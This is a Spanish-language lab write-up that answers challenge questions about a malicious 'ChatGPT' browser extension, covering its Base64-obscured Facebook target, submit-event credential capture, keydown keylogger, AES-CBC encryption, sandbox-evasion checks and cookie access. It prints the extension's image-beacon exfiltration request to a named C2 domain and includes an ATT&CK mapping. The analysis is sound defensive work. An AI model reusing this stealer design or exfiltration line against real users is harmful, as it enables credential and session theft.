## 🧩 Escenario del Laboratorio

**Contexto**: Varios empleados reportan comportamiento inusual en sus navegadores tras instalar una extensión llamada "ChatGPT". Cuentas comprometidas y fuga de información sensible activan una alerta en el SOC.

**Objetivo**: Analizar los componentes de la extensión maliciosa, identificar mecanismos de robo de datos, técnicas de exfiltración encubierta y anti-análisis.

**Herramientas**: ExtAnalysis, CRX Viewer.

**Tácticas**: Credential Access | Collection | Command and Control | Exfiltration.

El laboratorio provee los archivos fuente de la extensión (`.js`, `.json`, `.html`, `.gif`) para análisis estático.

### 📦 Preparación del Entorno

<img width="861" height="99" alt="Archivos fuente de la extensión entregados por el laboratorio" src="https://github.com/user-attachments/assets/b8d9b81c-9c9c-4440-abc4-6e4eaeeea091" />

Antes de iniciar el análisis, empaquetamos los archivos de la extensión en un archivo `.crx` para poder subirlos a ExtAnalysis y CRXViewer:

```text
zip -r extension.crx app.js crypto.js loader.js manifest.json ui.html img.GIF
```

### 📖 Análisis Preliminar – manifest.json

Antes de iniciar con las preguntas del laboratorio, realizamos un análisis del archivo `manifest.json`.

<img width="1280" height="685" alt="Contenido del manifest.json de la extensión" src="https://github.com/user-attachments/assets/de5da17e-2d2b-42f9-a2fd-48429ae7a2eb" />

### **Metadata de la Extensión**

| Campo | Valor | Observación |
|-------|-------|-------------|
| name | "ChatGPT" | Impersonación de marca legítima (OpenAI) |
| version | "1.0" | Sin historial de versiones |
| manifest_version | 2 | Versión legacy (MV3 es el estándar actual) |
| description | "An AI-powered assistant extension." | Descripción genérica para aparentar legitimidad |

### **Permisos Declarados**

| Permiso | Capacidad |
|---------|-----------|
| tabs | Ver URLs y títulos de todas las pestañas abiertas |
| `http://*/*` | Acceso completo a toda web HTTP |
| `https://*/*` | Acceso completo a toda web HTTPS |
| storage | Persistir datos localmente en el navegador |
| webRequest | Interceptar y monitorear todas las peticiones de red |
| webRequestBlocking | Modificar o bloquear peticiones en tiempo real |
| cookies | Leer, escribir y robar cookies de cualquier sitio |

### **Componentes de la Extensión**

**Background Script** (`system/loader.js`)
```json
"background": {
    "scripts": ["system/loader.js"],
    "persistent": true
}
```
Corre permanentemente desde el inicio del navegador (`persistent: true`). Es el componente de carga del payload principal.

**Content Script** (`core/app.js`)
```json
"content_scripts": [{
    "matches": ["<all_urls>"],
    "js": ["core/app.js"]
}]
```
Se inyecta en **todas las páginas web** visitadas por el usuario. Tiene acceso directo al DOM, pudiendo leer formularios, inputs y contraseñas.

## 📋 Preguntas del Laboratorio & Respuestas

### 1. Codificación de las URL

**Q1.** Which encoding method does the browser extension use to obscure target URLs, making them more difficult to detect during analysis?

Posterior al análisis del `manifest.json`, nos dirigimos a `app.js`. Podemos identificar una URL encodeada en **Base64**, reconocible por los caracteres `==` al final de la cadena. Al decodear en CyberChef, confirmamos que se trata de `www.facebook.com`, lo que indica que la extensión implementa un listener específicamente orientado a ese dominio. Igual, el código compara el Base64 sin decodificarlo, así que nunca coincide con el dominio.  

<img width="1280" height="686" alt="Cadena Base64 en el código de app.js" src="https://github.com/user-attachments/assets/20491f03-e5bc-41d6-a738-85924734e131" />

> **R:** `Base64`

### 2. Sitio que vigila la extensión

**Q2.** Which website does the extension monitor for data theft, targeting user accounts to steal sensitive information?

Resultado directo de la decodificación Base64 realizada en la pregunta anterior.  

<img width="1280" height="684" alt="Cadena Base64 decodificada en CyberChef como www.facebook.com" src="https://github.com/user-attachments/assets/37539576-f4a7-40c1-a385-c637186a8b47" />

> **R:** `www.facebook.com`

### 3. Elemento HTML que envía los datos

**Q3.** Which type of HTML element is utilized by the extension to send stolen data?

Continuando el análisis de `app.js`, podemos identificar el uso de una técnica conocida como **Image Beacon**, mediante la cual se exfiltran datos a través de imágenes. El flujo funciona de la siguiente manera:  
1. Se crea un elemento `<img>` en el DOM.  
2. Al asignar `img.src`, el navegador realiza automáticamente: `GET https://Mo.Elshaheedy.com/collect?data=[credenciales_cifradas_AES]`.  
3. El servidor C2 recibe las credenciales en el query string de la request.  

<img width="1280" height="686" alt="Código de app.js que crea el elemento de imagen para exfiltrar datos" src="https://github.com/user-attachments/assets/47a4d8f2-82df-43c4-acbd-cba0a373eb79" />

  
> **R:** `<img>`

### 4. Condición que la desactiva

**Q4.** What is the first specific condition in the code that triggers the extension to deactivate itself?

Trasladando el análisis al archivo `loader.js`, el código evalúa dos condiciones secuenciales para detectar entornos de sandbox o análisis automatizado:  

**1ra condición** → `navigator.plugins.length === 0`  
Verifica si el navegador tiene **cero plugins instalados**. Los entornos de análisis automatizado generalmente no tienen plugins registrados.  

**2da condición** → `/HeadlessChrome/.test(navigator.userAgent)`  
Busca la string `"HeadlessChrome"` en el User-Agent del navegador.  

Este script es el encargado de cargar el payload principal `app.js`. 

<img width="1280" height="684" alt="Condiciones anti-análisis dentro de loader.js" src="https://github.com/user-attachments/assets/16f2b2f8-d77a-4235-8e9b-132baa8ad4ef" />

> **R:** `navigator.plugins.length === 0`

### 5. Evento que captura formularios

**Q5.** Which event does the extension capture to track user input submitted through forms?

Retornando al análisis de `app.js`, la extensión registra un event listener sobre el evento `submit` de formularios web. Dicho listener captura los campos `username`, `email` y `password` únicamente si contienen contenido, para posteriormente encriptarlos y transmitirlos al servidor C2.  

<img width="1280" height="684" alt="Listener del evento submit en app.js" src="https://github.com/user-attachments/assets/a0482995-0dbd-4510-94b5-770ba00bfa94" />

> **R:** `submit`

### 6. Captura de teclado

**Q6.** Which API or method does the extension use to capture and monitor user keystrokes?

En `app.js` existe un módulo de **keylogger**. Registra un event listener a nivel de documento sobre el evento `keydown`, capturando cada tecla presionada por el usuario independientemente del campo.  

<img width="1280" height="683" alt="Event listener keydown del keylogger en app.js" src="https://github.com/user-attachments/assets/5b0a805e-0e3c-4386-8c1d-9d94db25cf20" />

> **R:** `keydown`

### 7. Dominio de exfiltración

**Q7.** What is the domain where the extension transmits the exfiltrated data?

Durante el análisis del Image Beacon en `app.js` (Q3), pudimos observar la URL completa del servidor C2. 

<img width="1280" height="683" alt="URL del servidor C2 en el código de app.js" src="https://github.com/user-attachments/assets/3c8cd8a1-3cad-450d-ae8c-4e48e5377425" />

> **R:** `mo.elshaheedy.com`

### 8. Función que roba credenciales

**Q8.** Which function in the code is used to exfiltrate user credentials, including the username and password?

En `app.js` la función responsable de orquestar el proceso de exfiltración construye un objeto `.JSON` con los campos `user`, `pass` y `site`, los cuales son encriptados mediante AES y transmitidos al C2 a través del Image Beacon analizado en Q3.  

<img width="1117" height="136" alt="Definición de la función de exfiltración en app.js" src="https://github.com/user-attachments/assets/7a72845f-873b-4277-91eb-84ed33409ac1" />

> **R:** `exfiltrateCredentials(username, password)`

### 9. Cifrado de los datos robados

**Q9.** Which encryption algorithm is applied to secure the data before sending?

En `app.js` podemos localizar la función de cifrado: toma el objeto `.JSON` con `usuario`, `contraseña` y `sitio web`, lo cifra con **AES-CBC** utilizando un **vector de inicialización (IV)** generado aleatoriamente, y finalmente lo convierte a **Base64**.  

<img width="1280" height="590" alt="Función de cifrado AES-CBC con IV aleatorio en app.js" src="https://github.com/user-attachments/assets/a5aee07c-74b8-421d-9bc7-adc16fe84315" />

> **R:** `AES`

### 10. Acceso a datos de sesión

**Q10.** What does the extension access to store or manipulate session-related data and authentication information?

Retomando el `manifest.json`, entre los permisos declarados podemos ver acceso a las **cookies** del navegador. Las cookies de sesión permiten secuestrar sesiones autenticadas sin conocer las credenciales del usuario.  

<img width="1280" height="481" alt="Permiso de cookies declarado en el manifest.json" src="https://github.com/user-attachments/assets/8e4a600b-636f-498a-bbcd-af784e3a3b18" />

> **R:** `cookies`

## 🎯 MITRE ATT&CK Mapping

| Táctica | Técnica | ID | Descripción Observada |
|---------|---------|----|-----------------------|
| Persistence | Software Extensions: Browser Extensions | T1176.001 | Extensión maliciosa cuyo event listener `submit` captura credenciales de formularios |
| Collection | Input Capture: Keylogging | T1056.001 | Event listener `keydown` registra todas las teclas presionadas |
| Defense Evasion | Virtualization/Sandbox Evasion | T1497 | Checks `navigator.plugins` y `HeadlessChrome` en loader.js |
| Defense Evasion | Obfuscated Files or Information | T1027 | URLs target encodeadas en Base64 |
| Command and Control | Application Layer Protocol: Web Protocols | T1071.001 | Exfiltración via Image Beacon a mo.elshaheedy.com |
| Exfiltration | Exfiltration Over C2 Channel | T1041 | Credenciales AES+Base64 enviadas via img.src GET request |
| Credential Access | Steal Web Session Cookie | T1539 | Permiso `cookies` para secuestro de sesiones activas |

## 🔬 Herramientas Utilizadas

**Análisis de Extensión**

- **ExtAnalysis**: Análisis automático de extensión Chrome
- **CRX Viewer**: Inspección de archivos fuente
- **CyberChef**: Base64 decode de URLs ofuscadas
